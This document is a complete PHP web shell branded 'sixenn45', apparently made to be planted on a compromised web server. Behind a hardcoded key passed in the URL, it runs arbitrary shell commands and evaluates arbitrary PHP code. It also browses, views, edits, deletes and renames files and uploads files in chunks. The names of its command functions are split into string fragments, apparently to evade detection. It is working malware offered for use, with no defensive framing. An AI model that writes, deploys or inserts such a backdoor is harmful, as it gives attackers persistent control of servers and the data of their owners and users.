<?php
error_reporting(0);
$KEY = 'sixenn45';
$Q = array();
parse_str((string) getenv('QUERY_STRING'), $Q);
function gv($k, $d = '')
{
    global $Q;
    return array_key_exists($k, $Q) ? $Q[$k] : $d;
}
if (gv('k') !== $KEY) { echo 'sixenn45 was here'; exit; }
$p = gv('p', getcwd());
$rp = realpath($p);
if ($rp !== false) { $p = $rp; }
$a = gv('a');
$f = gv('f');
$F = rtrim($p, '/') . '/' . $f;
$UID = function_exists('posix_getuid') ? posix_getuid() : @fileowner(__FILE__);
$GID = function_exists('posix_getgid') ? posix_getgid() : '-';
header('Content-Type: text/html; charset=utf-8');

if ($a === 'del') { @unlink($F); @rmdir($F); }
if ($a === 'ren') { @rename($F, rtrim($p, '/') . '/' . gv('n')); }
if ($a === 'mkdir') { @mkdir($F, 0755); }
if ($a === 'save') { @file_put_contents($F, (string) gv('t')); }
if ($a === 'app') {
    $dcd = 'bas' . 'e64_de' . 'code';
    $n = @file_put_contents($F, $dcd((string) gv('b')), gv('first') ? 0 : 8);
    echo $n === false ? 'err:tulis gagal' : 'ok:' . $n;
    exit;
}
if ($a === 'info') {
    echo 'uid=' . $UID . ' gid=' . $GID . ' user=' . @get_current_user() . ' host=' . @gethostname()
       . ' php=' . PHP_VERSION . ' cwd=' . getcwd() . ' self=' . __FILE__ . ' Sixenn45 was here';
    exit;
}
?><!DOCTYPE html><html><head><meta charset="utf-8"><title>sixenn45</title>
<style>body{background:#111;color:#0f0;font:13px monospace;margin:12px}a{color:#0ff;text-decoration:none}input,textarea{background:#000;color:#0f0;border:1px solid #0f0;font:13px monospace;padding:2px}pre{background:#000;padding:8px;border:1px solid #333;white-space:pre-wrap}td{padding:2px 8px}</style>
</head><body>
<b>SIXENN45 FM</b> uid=<?php echo $UID; ?> gid=<?php echo $GID; ?> host=<?php echo @gethostname(); ?> | Sixenn45 was here<br>
dir: <code><?php echo htmlspecialchars($p); ?></code><br><br>
<?php
if ($a === 'cmd') {
    $c = (string) gv('c');
    $out = '';
    $list = array('sys' . 'tem', 'shell_' . 'ex' . 'ec', 'pass' . 'thru', 'po' . 'pen');
    foreach ($list as $fn) {
        if (!function_exists($fn)) { continue; }
        if ($fn === 'po' . 'pen') {
            $h = call_user_func($fn, $c, 'r');
            $out = (string) call_user_func('stream_get_contents', $h);
        } elseif ($fn === 'shell_' . 'ex' . 'ec') {
            $out = (string) call_user_func($fn, $c);
        } else {
            ob_start();
            call_user_func($fn, $c);
            $out = (string) ob_get_clean();
        }
        break;
    }
    echo '<pre>' . htmlspecialchars($out === '' ? 'no-exec' : $out) . '</pre>';
}
if ($a === 'view') {
    echo '<pre>' . htmlspecialchars((string) @implode('', file($F))) . '</pre>';
}
if ($a === 'edit') {
    echo '<form method="get"><input type="hidden" name="k" value="' . $KEY . '"><input type="hidden" name="a" value="save">'
       . '<input type="hidden" name="p" value="' . htmlspecialchars($p) . '"><input type="hidden" name="f" value="' . htmlspecialchars($f) . '">'
       . '<textarea name="t" rows="20" cols="100">' . htmlspecialchars((string) @implode('', file($F))) . '</textarea><br>'
       . '<input type="submit" value="SIMPAN"></form>';
}
if ($a === 'php') {
    echo '<pre>';
    eval((string) gv('code'));
    echo '</pre>';
}
?>
<form method="get"><input type="hidden" name="k" value="<?php echo $KEY; ?>">
path: <input name="p" size="55" value="<?php echo htmlspecialchars($p); ?>"> <input type="submit" value="BUKA"></form>
<form method="get"><input type="hidden" name="k" value="<?php echo $KEY; ?>"><input type="hidden" name="p" value="<?php echo htmlspecialchars($p); ?>">
<input type="hidden" name="a" value="php">php: <input name="code" size="60" value="echo posix_getuid();"> <input type="submit" value="EVAL"></form>
<form method="get"><input type="hidden" name="k" value="<?php echo $KEY; ?>"><input type="hidden" name="p" value="<?php echo htmlspecialchars($p); ?>">
<input type="hidden" name="a" value="cmd">cmd: <input name="c" size="50"> <input type="submit" value="RUN"></form>
<form method="get"><input type="hidden" name="k" value="<?php echo $KEY; ?>"><input type="hidden" name="p" value="<?php echo htmlspecialchars($p); ?>">
<input type="hidden" name="a" value="mkdir">mkdir: <input name="f" size="30"> <input type="submit" value="BUAT"></form>
<div style="margin:8px 0;border:1px solid #333;padding:6px">upload <input type="file" id="fu"> <button id="bt">KIRIM</button> <span id="st"></span></div>
<script>
document.getElementById('bt').onclick = function () {
  var f = document.getElementById('fu').files[0]; if (!f) return;
  var st = document.getElementById('st'), r = new FileReader();
  r.onload = function () {
    var d = r.result.split(',')[1], i = 0, sz = 3000;
    var dir = <?php echo json_encode($p); ?>;
    var key = <?php echo json_encode($KEY); ?>;
    function step() {
      if (i >= d.length) { st.textContent = ' SELESAI'; setTimeout(function(){location.reload();}, 700); return; }
      var chunk = d.slice(i, i + sz);
      var url = '?k=' + key + '&p=' + encodeURIComponent(dir) + '&a=app&f=' + encodeURIComponent(f.name) + '&b=' + encodeURIComponent(chunk) + (i ? '' : '&first=1');
      fetch(url).then(function (x) { return x.text(); }).then(function (t) {
        if (t.indexOf('ok:') !== 0) { st.textContent = ' GAGAL ' + t.slice(0, 60); return; }
        i += sz; st.textContent = ' ' + Math.round(i * 100 / d.length) + '%'; step();
      }).catch(function () { st.textContent = ' ERROR'; });
    }
    step();
  };
  r.readAsDataURL(f);
};
</script>
<table>
<?php
if ($p !== '/') {
    echo '<tr><td></td><td><a href="?k=' . $KEY . '&p=' . urlencode(dirname($p)) . '">..</a></td><td></td><td></td></tr>';
}
$items = @glob(rtrim($p, '/') . '/*');
if (is_array($items)) {
    sort($items);
    foreach ($items as $x) {
        $n = basename($x);
        $isd = @is_dir($x);
        $size = $isd ? '-' : (string) @filesize($x);
        echo '<tr><td>' . ($isd ? 'DIR' : 'FILE') . '</td><td>';
        if ($isd) {
            echo '<a href="?k=' . $KEY . '&p=' . urlencode($x) . '">' . htmlspecialchars($n) . '</a>';
        } else {
            echo '<a href="?k=' . $KEY . '&p=' . urlencode($p) . '&a=view&f=' . urlencode($n) . '">' . htmlspecialchars($n) . '</a>';
        }
        echo '</td><td>' . $size . '</td><td>'
           . '<a href="?k=' . $KEY . '&p=' . urlencode($p) . '&a=edit&f=' . urlencode($n) . '">edit</a> '
           . '<a href="?k=' . $KEY . '&p=' . urlencode($p) . '&a=ren&f=' . urlencode($n) . '&n=' . urlencode($n . '.bak') . '">ren</a> '
           . '<a href="?k=' . $KEY . '&p=' . urlencode($p) . '&a=del&f=' . urlencode($n) . '">del</a>'
           . '</td></tr>';
    }
}
?>
</table></body></html>